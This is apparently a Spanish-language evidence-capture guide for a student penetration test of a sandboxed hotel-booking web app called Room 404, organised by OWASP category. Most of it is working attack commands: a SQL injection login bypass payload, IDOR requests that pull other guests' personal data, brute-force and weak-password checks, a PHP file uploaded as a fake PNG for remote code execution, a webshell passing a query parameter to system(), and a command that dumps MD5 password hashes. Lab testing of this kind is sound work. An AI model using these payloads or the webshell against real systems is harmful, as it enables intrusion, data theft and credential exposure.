# Guía de capturas de evidencia — Room 404

> Para cada fila: **corré el comando, tomá la captura** (que se vea la URL/comando y el resultado)
> y guardala en `evidencias/screenshots/` con el **nombre indicado** (`.png`).
>
> ⚠️ **ORDEN IMPORTANTE:** tomá primero TODAS las capturas (incluidas las de RCE/post-explotación).
> La **limpieza de los webshells va de última** (ver el final de esta guía), porque borra la evidencia.
>
> Requisito previo: tener la cookie del usuario de prueba en `cookies_user1.txt` (Paso 9).
> Si reiniciaste la terminal, volvé a loguearte:
> ```bash
> curl -sk -o /dev/null -c cookies_user1.txt -X POST https://room404.iti922.tusandbox.com/login.php \
>   --data-urlencode "email=testuno@example.com" --data-urlencode "password=Prueba123!"
> ```

---

## Reconocimiento (A05)

**`recon_headers_01`** — fingerprinting por cabeceras
```bash
curl -sI https://room404.iti922.tusandbox.com
```

**`recon_map_01`** — mapa de la app
```bash
curl -sk https://room404.iti922.tusandbox.com | grep -oiE '(href|action)="[^"]*"' | sort -u
```

**`misconfig_headers_01`** — cabeceras de seguridad ausentes
```bash
for h in strict-transport-security content-security-policy x-frame-options x-content-type-options; do
  if curl -skI https://room404.iti922.tusandbox.com | grep -qi "$h"; then echo "PRESENTE: $h"; else echo "AUSENTE:  $h"; fi
done
```

## V-01 — SQLi bypass de login (A03)

**`login_baseline_01`** — login fallido normal
```bash
curl -sk -i -X POST https://room404.iti922.tusandbox.com/login.php \
  --data-urlencode "email=test@test.com" --data-urlencode "password=incorrecta123" | head -15
```

**`login_sqli_01`** — payload SQLi (respuesta 302)
```bash
curl -sk -i -X POST https://room404.iti922.tusandbox.com/login.php \
  --data-urlencode "email=' OR '1'='1' -- -" --data-urlencode "password=x" | head -15
```

**`login_sqli_admin_01`** — confirmación: entramos como admin
> Usá la cookie PHPSESSID que devolvió el comando anterior:
```bash
curl -sk -b "PHPSESSID=<PEGÁ_LA_COOKIE>" https://room404.iti922.tusandbox.com/index.php \
  | grep -oiE '(hola[^<]*|admin[^<]*|logout)'
```

## V-02 — IDOR en reservas (A01)

**`idor_ver_reserva_01`** — ver reservas ajenas con usuario sin reservas
```bash
for i in 1 2 3; do echo "=== id=$i ==="; curl -sk -b cookies_user1.txt \
  "https://room404.iti922.tusandbox.com/ver_reserva.php?id=$i" \
  | grep -oiE '(Reserva #[0-9]+|Cliente[^<]*|Email[^<]*|Hotel[^<]*)'; done
```

**`idor_ver_reserva_02`** — PII filtrada (texto plano)
```bash
curl -sk -b cookies_user1.txt "https://room404.iti922.tusandbox.com/ver_reserva.php?id=1" \
  | sed 's/<[^>]*>//g' | grep -vE '^[[:space:]]*$' | sed -n '1,40p'
```

## V-04 — Fallos de autenticación (A07)

**`auth_bruteforce_01`** — sin bloqueo tras 10 intentos
```bash
for i in $(seq 1 10); do curl -sk -o /dev/null -w "intento $i -> HTTP %{http_code}\n" -X POST \
  https://room404.iti922.tusandbox.com/login.php \
  --data-urlencode "email=ana@mail.cr" --data-urlencode "password=incorrecta$i"; done
```

**`auth_weakpass_01`** — registro acepta pass "123"
```bash
curl -sk -o /dev/null -w "pass '123' -> HTTP %{http_code}\n" -X POST \
  https://room404.iti922.tusandbox.com/registro.php \
  --data-urlencode "nombre=Debil" --data-urlencode "email=debil$(date +%s)@example.com" \
  --data-urlencode "password=123"
```

## V-05 — Reserva "pagada" sin pagar (A04)

**`a04_reserva_pagada_01`** — Mis reservas muestra estado "pagada"
```bash
curl -sk -b cookies_user1.txt "https://room404.iti922.tusandbox.com/mis_reservas.php" \
  | sed 's/<[^>]*>//g' | grep -vE '^[[:space:]]*$' | sed -n '1,30p'
```

## V-06 — Upload → RCE (A04 / CWE-434)

**`rce_upload_01`** — subir el .php como comprobante
```bash
cat > /tmp/poc_room404.php <<'PHP'
<?php echo "RCE_POC_ROOM404_OK"; ?>
PHP
curl -sk -b cookies_user1.txt -i -X POST https://room404.iti922.tusandbox.com/reservar.php \
  -F "habitacion_id=1" -F "fecha_entrada=2026-12-20" -F "fecha_salida=2026-12-22" \
  -F "comprobante=@/tmp/poc_room404.php;type=image/png" -F "confirmar=1" | head -12
```

**`rce_exec_01`** — el servidor ejecuta el PHP
```bash
curl -sk "https://room404.iti922.tusandbox.com/uploads/poc_room404.php"
```

## Post-explotación

**`postexp_id_01`** / **`postexp_host_01`** — ejecución de comandos
```bash
cat > /tmp/s.php <<'PHP'
<?php echo "OUT_START\n"; system($_GET['c'] ?? 'id'); echo "\nOUT_END"; ?>
PHP
curl -sk -b cookies_user1.txt -o /dev/null -X POST https://room404.iti922.tusandbox.com/reservar.php \
  -F "habitacion_id=1" -F "fecha_entrada=2026-12-20" -F "fecha_salida=2026-12-22" \
  -F "comprobante=@/tmp/s.php;type=image/png" -F "confirmar=1"
curl -sk "https://room404.iti922.tusandbox.com/uploads/s.php?c=id"
curl -sk "https://room404.iti922.tusandbox.com/uploads/s.php?c=whoami;hostname;uname%20-a"
```

**`a02_md5_dump_01`** — contraseñas en MD5 (A02)
```bash
curl -sk "https://room404.iti922.tusandbox.com/uploads/s.php?c=grep%20-A%2010%20%22INSERT%20INTO%20usuarios%22%20/var/www/html/db/room404.sql"
```

---

## 🧹 Limpieza (HACER DE ÚLTIMO, después de todas las capturas)

```bash
curl -sk "https://room404.iti922.tusandbox.com/uploads/s.php?c=rm%20/var/www/html/uploads/poc_room404.php%20/var/www/html/uploads/s.php"
```
Verificar que se borraron:
```bash
curl -sk -o /dev/null -w "poc -> %{http_code}\n" "https://room404.iti922.tusandbox.com/uploads/poc_room404.php"
curl -sk -o /dev/null -w "s   -> %{http_code}\n" "https://room404.iti922.tusandbox.com/uploads/s.php"
```
(Ambos deberían dar 404.) De todas formas, para la defensa se levanta la caja limpia con
`vagrant destroy -f && vagrant up`.
